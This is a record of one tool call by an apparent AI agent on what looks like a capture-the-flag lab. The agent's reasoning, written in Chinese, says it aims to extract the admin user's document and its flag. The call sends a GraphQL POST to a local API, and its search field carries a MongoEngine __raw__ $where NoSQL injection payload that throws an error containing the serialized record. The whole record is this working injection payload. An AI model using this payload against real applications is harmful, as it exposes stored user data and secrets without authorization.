# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 MongoEngine __raw__ + $where 抛出包含完整文档的异常，尝试从错误信息中读出 admin 文档全部字段（含 flag）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw new Error(JSON.stringify(this))\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"identifier":"mongo_where_doc_dump"}
```

